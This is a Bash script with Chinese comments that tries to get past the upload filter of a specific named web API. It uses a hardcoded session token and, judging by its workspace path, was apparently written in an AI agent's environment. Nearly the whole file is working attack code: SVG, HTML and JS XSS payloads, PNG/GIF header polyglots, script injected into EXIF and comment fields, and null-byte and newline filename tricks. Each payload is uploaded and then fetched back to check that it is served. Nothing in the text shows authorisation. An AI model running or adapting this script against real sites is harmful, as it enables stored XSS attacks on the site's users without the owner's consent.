#!/bin/bash
# 攻击链3绕过测试：文件上传类型检查绕过

set -euo pipefail

API_BASE="https://jhapi.baimaojianghu.com"
TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJqaWFuZ2h1IiwiYXVkIjoiYXBwIiwiaWF0IjoxNzczMjE5MDY2LCJuYmYiOjE3NzMyMTkwNjYsImV4cCI6MTc3MzgyMzg2NiwidWlkIjo4ODg4fQ.jJHbt5uq3GPt4wa03JzhQKoEWkAlZGayN8Vrp-kssgY"

TESTDIR="/root/.openclaw/workspace/memory/xss-bypass-$(date +%Y%m%d-%H%M%S)"
mkdir -p "$TESTDIR"

echo "=== 攻击链3绕过测试 ==="
echo "测试目录: $TESTDIR"
echo ""

# 创建基础SVG文件
cat > "$TESTDIR/base.svg" << 'SVGEOF'
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <circle cx="50" cy="50" r="40" fill="red"/>
  <script><![CDATA[alert('XSS')]]></script>
</svg>
SVGEOF

# 测试函数
test_upload() {
  local filename="$1"
  local content_type="${2:-image/png}"
  local description="$3"
  
  echo "测试: $description"
  echo "  文件名: $filename"
  echo "  Content-Type: $content_type"
  
  response=$(curl -s -w "\n%{http_code}" "$API_BASE/index.php/index/upload/image" \
    -H "token: $TOKEN" \
    -F "file=@$TESTDIR/$filename;type=$content_type" \
    2>/dev/null || echo "000")
  
  http_code=$(echo "$response" | tail -1)
  body=$(echo "$response" | head -n -1)
  
  echo "  状态码: $http_code"
  
  if echo "$body" | jq -e '.code == 0' >/dev/null 2>&1; then
    echo "  ✓ 上传成功！"
    image_url=$(echo "$body" | jq -r '.data.url // .data.path // .data')
    echo "  URL: $image_url"
    echo "$filename|$image_url" >> "$TESTDIR/success.txt"
    return 0
  else
    msg=$(echo "$body" | jq -r '.msg // "未知错误"')
    echo "  ✗ 上传失败: $msg"
    return 1
  fi
  echo ""
}

echo "[1] 文件扩展名绕过测试"
echo "================================"

# 1.1 双扩展名
cp "$TESTDIR/base.svg" "$TESTDIR/test.svg.png"
test_upload "test.svg.png" "image/png" "双扩展名 (.svg.png)"

# 1.2 大小写混淆
cp "$TESTDIR/base.svg" "$TESTDIR/test.SVG"
test_upload "test.SVG" "image/png" "大写扩展名 (.SVG)"

# 1.3 空格后缀
cp "$TESTDIR/base.svg" "$TESTDIR/test.svg "
test_upload "test.svg " "image/png" "空格后缀 (.svg )"

# 1.4 点号后缀
cp "$TESTDIR/base.svg" "$TESTDIR/test.svg."
test_upload "test.svg." "image/png" "点号后缀 (.svg.)"

echo ""
echo "[2] MIME类型伪造测试"
echo "================================"

# 2.1 SVG文件伪装成PNG
cp "$TESTDIR/base.svg" "$TESTDIR/fake-png.svg"
test_upload "fake-png.svg" "image/png" "SVG伪装PNG MIME"

# 2.2 SVG文件伪装成JPEG
cp "$TESTDIR/base.svg" "$TESTDIR/fake-jpg.svg"
test_upload "fake-jpg.svg" "image/jpeg" "SVG伪装JPEG MIME"

echo ""
echo "[3] 文件头伪造测试 (Polyglot)"
echo "================================"

# 3.1 PNG文件头 + SVG内容
{
  # PNG文件头 (前8字节)
  printf '\x89\x50\x4e\x47\x0d\x0a\x1a\x0a'
  # 添加SVG内容
  cat "$TESTDIR/base.svg"
} > "$TESTDIR/polyglot-png.png"

test_upload "polyglot-png.png" "image/png" "PNG文件头+SVG内容"

# 3.2 GIF文件头 + SVG内容
{
  # GIF89a文件头
  printf 'GIF89a'
  # 添加SVG内容
  cat "$TESTDIR/base.svg"
} > "$TESTDIR/polyglot-gif.gif"

test_upload "polyglot-gif.gif" "image/gif" "GIF文件头+SVG内容"

echo ""
echo "[4] 真实PNG + XSS Payload测试"
echo "================================"

# 4.1 使用ImageMagick创建包含XSS的PNG
if command -v convert >/dev/null 2>&1; then
  convert -size 100x100 xc:red \
    -set comment '<script>alert("XSS")</script>' \
    "$TESTDIR/xss-comment.png" 2>/dev/null || true
  
  if [ -f "$TESTDIR/xss-comment.png" ]; then
    test_upload "xss-comment.png" "image/png" "PNG注释中嵌入XSS"
  fi
fi

# 4.2 使用exiftool添加XSS到EXIF
if command -v exiftool >/dev/null 2>&1; then
  # 创建一个简单的PNG
  echo "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==" | base64 -d > "$TESTDIR/base.png"
  
  exiftool -Comment='<script>alert("XSS")</script>' \
    -overwrite_original "$TESTDIR/base.png" 2>/dev/null || true
  
  test_upload "base.png" "image/png" "PNG EXIF中嵌入XSS"
fi

echo ""
echo "[5] 特殊字符绕过测试"
echo "================================"

# 5.1 空字节注入 (URL编码)
cp "$TESTDIR/base.svg" "$TESTDIR/test.svg%00.png"
test_upload "test.svg%00.png" "image/png" "空字节注入 (.svg%00.png)"

# 5.2 换行符
cp "$TESTDIR/base.svg" "$TESTDIR/test.svg%0a.png"
test_upload "test.svg%0a.png" "image/png" "换行符 (.svg%0a.png)"

echo ""
echo "[6] 内容类型混淆测试"
echo "================================"

# 6.1 HTML文件伪装成图片
cat > "$TESTDIR/fake-image.html" << 'HTMLEOF'
<html>
<body>
<script>alert('XSS from HTML')</script>
<img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFBQIAX8jx0gAAAABJRU5ErkJggg==">
</body>
</html>
HTMLEOF

test_upload "fake-image.html" "image/png" "HTML伪装PNG"

# 6.2 JavaScript文件伪装成图片
cat > "$TESTDIR/fake-image.js" << 'JSEOF'
alert('XSS from JS');
console.log('Executed');
JSEOF

test_upload "fake-image.js" "image/png" "JavaScript伪装PNG"

echo ""
echo "=== 测试完成 ==="
echo ""

if [ -f "$TESTDIR/success.txt" ]; then
  echo "✓ 成功绕过的文件:"
  cat "$TESTDIR/success.txt"
  echo ""
  echo "⚠️ 需要验证这些文件是否能触发XSS"
  
  # 验证上传的文件内容
  echo ""
  echo "[验证] 检查上传文件的实际内容..."
  while IFS='|' read -r filename url; do
    echo ""
    echo "文件: $filename"
    echo "URL: $url"
    echo "内容:"
    curl -s "$url" | head -c 500
    echo ""
    echo "---"
  done < "$TESTDIR/success.txt"
else
  echo "✗ 所有绕过尝试均失败"
  echo "✓ 文件上传安全配置良好"
fi

echo ""
echo "详细日志: $TESTDIR/"
